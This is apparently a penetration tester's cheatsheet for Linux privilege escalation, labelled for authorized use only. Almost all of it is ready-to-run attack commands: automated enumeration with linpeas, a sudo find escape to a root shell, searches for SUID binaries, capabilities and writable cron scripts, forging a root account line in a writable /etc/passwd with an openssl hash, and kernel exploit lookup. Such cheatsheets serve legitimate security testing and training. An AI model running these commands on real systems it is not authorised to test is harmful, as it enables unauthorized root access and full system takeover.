# Cheatsheet — Linux Privilege Escalation. Authorized only.
## Automated enumeration first
```bash
./linpeas.sh | tee linpeas.out        # grab from your http.server
```
## Manual quick wins (check each)
**sudo rights** — then look the binary up on GTFOBins:
```bash
sudo -l
sudo /usr/bin/find . -exec /bin/sh \; -quit     # example GTFOBin escalation
```
**SUID binaries**
```bash
find / -perm -4000 -type f 2>/dev/null
# e.g. if 'cp'/'find'/'nmap'/'vim' is SUID → GTFOBins
```
**Capabilities**
```bash
getcap -r / 2>/dev/null                 # cap_setuid+ep on python/perl = root
```
**Cron jobs (writable scripts)**
```bash
cat /etc/crontab ; ls -la /etc/cron.*
```
**Writable /etc/passwd** → add a root user:
```bash
openssl passwd -1 -salt x pass123       # paste hash into a new root line
```
**Kernel exploits (last resort)**
```bash
uname -r ; searchsploit linux kernel $(uname -r | cut -d- -f1)
```
Reference: GTFOBins (https://gtfobins.github.io). **Next:** `hopeup sheet reporting`
